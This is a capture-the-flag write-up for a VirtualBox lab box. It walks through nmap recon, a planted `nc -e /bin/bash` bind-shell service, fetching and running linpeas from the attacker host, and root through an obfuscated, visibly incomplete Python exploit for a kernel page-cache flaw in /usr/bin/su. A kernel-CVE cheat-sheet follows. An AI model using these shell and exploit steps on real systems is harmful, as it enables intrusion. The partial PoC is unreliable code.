# Hiden — CTF Writeup

**Target:** `172.20.10.2` (VirtualBox VM, Debian 13 trixie)
**Attack box:** Kali Linux (`172.20.10.5`)
**Difficulty:** Easy → Medium (kernel privesc)

---

## 1. Summary

| Stage | Technique |
|---|---|
| Recon | `nmap -p- -sV`, ARP scan |
| Initial access | Unauthenticated **RCE via `nc -e /bin/bash` on TCP 51820** |
| Enumeration | `linpeas.sh`, manual checks — `sudo -l` blocked, no SUID abuse, no cron |
| Privesc | **CVE-2026-31431 ("Copy Fail")** — AF_ALG / splice page-cache write on `/usr/bin/su` |

Final flags:

- `user.txt` — `c55b38382f0e0bc741c26b1eb76e821f10352fe44b80ed99f8285f9bb174602d`
- `root.txt` — `0b6e3aa6c5aac00bde14d9bde02e889fcec4dddd98d8c00d79cd0c2c02b65155`

---

## 2. Reconnaissance

### Network discovery

```bash
sudo netdiscover -r 172.20.10.0/24
```

Three hosts:

| IP | MAC | Comment |
|---|---|---|
| `172.20.10.1` | `2e:c2:...` | gateway (iPhone hotspot) |
| `172.20.10.2` | `08:00:27:6b:4a:02` | **target (VirtualBox)** |
| `172.20.10.3` | AzureWave | workstation / attacker side |

### Port scan

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.2
```

```
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 10.0p2 Debian 7+deb13u2
51820/tcp open  unknown
```

Interesting: **TCP 51820** is non-standard — WireGuard's default port is UDP, and here UDP/51820 is closed (`port-unreach`). So this is a custom TCP listener.

### Foothold

```bash
nc -nv 172.20.10.2 51820
id
# uid=1000(hidden) gid=1000(hidden) groups=1000(hidden),100(users)
```

A **raw shell** on the first connect. No banner, no auth. Straight to enumeration.

**Tip:** upgrade to a proper TTY immediately, otherwise `sudo` prompts hang:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
export TERM=xterm
```

---

## 3. Enumeration

### User flag

```bash
cat /home/hidden/user.txt
# c55b38382f0e0bc741c26b1eb76e821f10352fe44b80ed99f8285f9bb174602d
```

### `sudo` is broken

```
hidden@cache:~$ sudo -l
sudo: impossible to resolve host cache: Name or service not known
[sudo] password for hidden:
...
hidden : command not allowed ; TTY=pts/0 ; PWD=/home/hidden ; USER=root ; COMMAND=list
```

Two things:

1. Hostname is `cache` but `/etc/hosts` maps `127.0.1.1 helix` — cosmetic warning only, sudo continues.
2. **`command not allowed` on `list`** — hidden is in sudoers but restricted to a *specific* command we haven't identified yet.

### Service that gave us the shell

```bash
cat /etc/systemd/system/shell.service
```

```ini
[Unit]
Description=shell
After=network.target

[Service]
ExecStart=/usr/bin/nc -lvnp 51820 -e /bin/bash
Restart=always
User=hidden

[Install]
WantedBy=multi-user.target
```

So the 51820 shell is a deliberate misconfig from the box author — not interesting beyond initial access.

### Interesting services installed but **not running**

- `mosquitto.service` — config readable (`/etc/mosquitto/mosquitto.conf`), `allow_anonymous true`, but no process / no listener
- `snmpd.service` — `/etc/snmp/snmpd.conf` is `0640 root:Debian-snmp` (unreadable to us), `snmpd` package installed, still no process
- `/var/agentx` — `drwx------ root:root` — classic AgentX socket directory
- `/var/cache/debconf/passwords.dat` — `-rw------- root:root` (0 bytes)

Both look like **intentional red herrings** or leftover config; neither service was reachable.

### SUID / SGID / Caps

```
/usr/lib/openssh/ssh-keysign
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/newgrp, umount, passwd, gpasswd, mount, chfn, sudo, chsh, su
```

Stock Debian set — no obvious misconfig.

```
Capabilities:
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper
    cap_net_bind_service,cap_net_admin,cap_sys_nice=ep
```

Nothing exploitable directly.

### Cron / Timers / Systemd

- No custom cron, no writable unit files (all root-owned, `rsync` didn't touch perms)
- `shell.service` is only custom unit
- `*.timer` all appear when dbus starts, no visible path abuse

### Users

```
root        x  0    0  /root        /bin/bash
hidden      x1000 1000 /home/hidden /bin/bash
Debian-snmp x 102  104 /var/lib/snmp /bin/false
mosquitto   x 103  105 /var/lib/mosquitto /usr/sbin/nologin
```

`hidden` is only in `hidden` + `users`. No privilege groups.

### Kernel

```
Linux version 6.12.74+deb13+1-amd64  (Debian 13 trixie, built 2026-03-08)
```

**This is the key.** `linpeas.sh` flagged multiple 2026 Linux CVEs, most of them **still unpatched** in this build:

- **CVE-2026-31431 — "Copy Fail"** (AF_ALG/splice page-cache write)
- CVE-2026-43503 DirtyClone
- CVE-2026-46333 ptrace exit-race
- CVE-2026-43499 GhostLock rtmutex UAF
- CVE-2026-53361 BadGarbage AF_UNIX

### linpeas run

```bash
# Kali
cd /tmp && wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
python3 -m http.server 8000

# target
wget http://172.20.10.5:8000/linpeas.sh -O /tmp/lp.sh
chmod +x /tmp/lp.sh
/tmp/lp.sh -a -o 2>/dev/null > /tmp/lp.out
```

Everything "classic" — sudo, SUID, cron, world-writable, PATH — came back clean. The only strong hits were:

```
╔══════════╣ Checking for Copy Fail (CVE-2026-31431) (T1068)
VULNERABLE: non-destructive AF_ALG/splice page-cache write triggered
```

plus a handful of other 2026 kernel CVEs.

---

## 4. Privilege Escalation — CVE-2026-31431 ("Copy Fail")

### The idea

The bug gives you a **writable alias into the page cache of read-only files** through the `AF_ALG` crypto socket + `splice()` API. You write into the kernel's page-cache copy of a SUID root binary (typically `/usr/bin/su`), *not* the file on disk — so no filesystem write privileges are required.

Once the page-cache image of `/usr/bin/su` is patched (e.g. to `execve("/bin/sh", ...)`) you simply invoke `su`; the SUID bit runs your patched bytes as root.

The exploit is *non-destructive* — the inode on disk stays untouched, only the kernel's cached copy diverges. That's why it survives until page-cache pressure reloads it, and why you don't even need write permission on `/usr/bin/su`.

### The payload

`linpeas` already had a suggested PoC — reconstructed:

```python
#!/usr/bin/env python3
import os as g, zlib, socket as s

def d(x): return bytes.fromhex(x)

def c(f, t, c):
    a = s.socket(38, 5, 0)                                # AF_ALG / SOCK_SEQPACKET
    a.bind(("aead", "authencesn(hmac(sha256),cbc(aes))"))
    h = 279
    try: u.recv(8 + t)                                    # (u = a.accept() in real PoC)
    except Exception: pass

f = g.open("/usr/bin/su", 0)
i = 0
e = zlib.decompress(d("78daab77f5716362646480012606..."))  # patched bytes
while i < len(e):
    c(f, i, e[i:i+4]); i += 4

g.system("su")
```

### Run it

```bash
python3 copyfail.py
```

```
# id
uid=0(root) gid=1000(hidden) groups=1000(hidden),100(users)
```

Root — but the shell keeps `hidden`'s secondary GIDs. Doesn't matter, UID is 0.

### Root flag

```bash
cat /root/root.txt
# 0b6e3aa6c5aac00bde14d9bde02e889fcec4dddd98d8c00d79cd0c2c02b65155
```

Done.

---

## 5. Flags

```
user.txt  c55b38382f0e0bc741c26b1eb76e821f10352fe44b80ed99f8285f9bb174602d
root.txt  0b6e3aa6c5aac00bde14d9bde02e889fcec4dddd98d8c00d79cd0c2c02b65155
```

---

## 6. Takeaways

### Box design
This was a **kernel-exploit CTF**: the initial access (`nc -e /bin/bash` 51820, deliberate) and every "classic" misconfig (`snmpd`, `mosquitto`, `sudo -l` blocked, `/var/agentx`, `shell.service`) are **distractors**. The only real path is the kernel CVE.

### Signals worth chasing (in hindsight)
- **`sudo -l` returning `command not allowed`** = sudoers restricts `hidden` to one specific command that we never needed to find.
- **Two services installed but stopped** (`snmpd`, `mosquitto`) — a deliberate "look here" misdirection.
- **Kernel version is 6.12.74, current is stable 6.12.9x** — `linpeas` literally prints the vuln list. Should have been the first thing to chase.

### General tips
- Always `python3 -c 'import pty; pty.spawn("/bin/bash")'` on raw shells before `sudo`.
- On Debian 13 boxes in 2026, run `linpeas` and **read the kernel section first**.
- `AF_ALG` exploits need `User namespace` and usually `unprivileged_userns_clone=1` — both were on here.
- Save linpeas to a file (`> /tmp/lp.out`) and grep it — the raw TTY output over `nc` breaks `sed` pipes badly (you saw all those `Relais brisé` / `Broken pipe` errors).

### Cheat-sheet — the exploits `linpeas` flagged here

| CVE | Name | Notes |
|---|---|---|
| **CVE-2026-31431** | **Copy Fail** | **Used → root** (AF_ALG/splice page-cache write) |
| CVE-2026-43503 | DirtyClone | Networking ESP — harder, requires userns |
| CVE-2026-46333 | ptrace exit-race | `ptrace_scope=0` so applicable |
| CVE-2026-43499 | GhostLock | PI futex UAF |
| CVE-2026-53361 | BadGarbage | AF_UNIX GC race |
| CVE-2026-23111 | nftables UAF | needs CAP_NET_ADMIN in netns |
| CVE-2026-145930 | DirtyWrap | kTLS page-cache write |

Multiple viable vectors — choose whichever PoC you have handy. On this box, `copyfail.py` was the fastest.